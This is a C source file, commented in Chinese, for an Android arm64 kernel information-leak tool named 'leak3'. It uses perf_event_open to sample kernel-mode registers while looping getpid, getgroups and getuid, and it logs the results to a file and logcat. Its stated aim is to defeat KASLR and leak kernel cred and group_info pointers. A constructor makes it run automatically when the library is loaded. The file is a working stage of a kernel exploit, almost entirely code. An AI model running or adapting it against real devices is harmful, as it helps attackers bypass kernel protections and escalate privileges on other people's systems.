/* leak3: 寄存器采样器（perf 软事件 CPU_CLOCK + REGS_INTR, x0..x30+SP）
 * 分阶段跑 getpid / getgroups / getuid，把每个唯一 IP 的寄存器组打到
 * /data/local/tmp/leak3.log 和 logcat（tag=leak3）。
 * 用途：验证 KASLR slide、泄漏 cred / group_info。
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <linux/perf_event.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdarg.h>
#include <dlfcn.h>

#define NREG 32
#define MAXU 512
#define RING_PAGES 256

static FILE *logfp = NULL;
static int (*p_logprint)(int, const char *, const char *, ...) = 0;

static struct perf_event_mmap_page *meta = NULL;
static char *data = NULL;
static size_t dsz = 0;
static int perf_fd = -1;

static struct { uint64_t ip; uint64_t r[NREG]; } uq[MAXU];
static int nuq = 0;

static void log_init(void) {
  void *h = dlopen("liblog.so", RTLD_NOW);
  if (h) p_logprint = (int (*)(int, const char *, const char *, ...))dlsym(h, "__android_log_print");
  logfp = fopen("/data/local/tmp/leak3.log", "w");
}
static void logf_(const char *fmt, ...) {
  va_list ap;
  va_start(ap, fmt);
  if (logfp) { vfprintf(logfp, fmt, ap); fflush(logfp); fsync(fileno(logfp)); }
  va_end(ap);
}
static void logb(const char *fmt, ...) { /* 同时进 logcat，少量 */
  char b[400];
  va_list ap;
  va_start(ap, fmt);
  vsnprintf(b, sizeof b, fmt, ap);
  va_end(ap);
  if (p_logprint) p_logprint(4, "leak3", "%s", b);
}

static int open_perf(void) {
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof pe);
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof pe;
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 20000; /* 20us */
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = 0xffffffffULL; /* x0..x30 + SP */
  pe.exclude_user = 1;
  pe.wakeup_events = 1;
  int fd = syscall(SYS_perf_event_open, &pe, 0, -1, -1, 0);
  if (fd < 0) { logb("perf open errno=%d", errno); logf_("# perf open errno=%d\n", errno); return -1; }
  size_t pg = 4096;
  dsz = (size_t)pg * RING_PAGES;
  char *base = mmap(NULL, pg + dsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (base == MAP_FAILED) { close(fd); return -1; }
  meta = (void *)base;
  data = base + pg;
  perf_fd = fd;
  return 0;
}

static void rec_copy(char *dst, unsigned long tail, unsigned sz) {
  unsigned long off = tail % dsz;
  if (off + sz <= dsz) memcpy(dst, data + off, sz);
  else {
    unsigned long n = dsz - off;
    memcpy(dst, data + off, n);
    memcpy(dst + n, data, sz - n);
  }
}

static void drain(const char *tag) {
  static char tmp[1024];
  __sync_synchronize();
  unsigned long head = meta->data_head, tail = meta->data_tail;
  int total = 0, keep = 0;
  while (tail < head) {
    struct perf_event_header h;
    rec_copy((char *)&h, tail, sizeof h);
    if (h.size < sizeof h || h.size > sizeof tmp) break;
    if (h.type == PERF_RECORD_SAMPLE) {
      rec_copy(tmp, tail, h.size);
      uint64_t ip = *(uint64_t *)(tmp + sizeof h);
      uint64_t *r = (uint64_t *)(tmp + sizeof h + 8);
      total++;
      if (keep < 1500) {
        keep++;
        logf_("%s ip=%016lx", tag, ip);
        for (int k = 0; k < NREG; k++) logf_(" %02d=%016lx", k, r[k]);
        logf_("\n");
        if (keep <= 8)
          logb("%s ip=%016lx x0=%016lx x1=%016lx x8=%016lx x9=%016lx x10=%016lx x28=%016lx x30=%016lx",
               tag, ip, r[0], r[1], r[8], r[9], r[10], r[28], r[30]);
      }
      if (ip == 0 && 0) {}
    }
    tail += h.size;
  }
  meta->data_tail = head;
  logb("%s done: total=%d unique_total=%d", tag, total, nuq);
  logf_("# %s total=%d\n", tag, total);
}

__attribute__((constructor))
static void leak3_main(void) {
  log_init();
  logb("start pid=%d uid=%d", getpid(), getuid());
  if (open_perf() < 0) return;

  /* 阶段 A: getpid（锚定 el0_svc / sys_getpid） */
  meta->data_tail = meta->data_head;
  for (long i = 0; i < 30000; i++) syscall(SYS_getpid);
  drain("A");

  /* 阶段 B: getgroups(0,NULL)（读写 cred->group_info） */
  meta->data_tail = meta->data_head;
  for (long i = 0; i < 30000; i++) syscall(SYS_getgroups, 0, 0);
  drain("B");

  /* 阶段 C: getuid（读 cred） */
  meta->data_tail = meta->data_head;
  for (long i = 0; i < 30000; i++) syscall(SYS_getuid);
  drain("C");

  logb("done nuq=%d", nuq);
  logf_("# END\n");
  if (logfp) { fflush(logfp); fsync(fileno(logfp)); }
  /* 不关闭 perf，hold 进程继续 pause；由外部 kill */
}
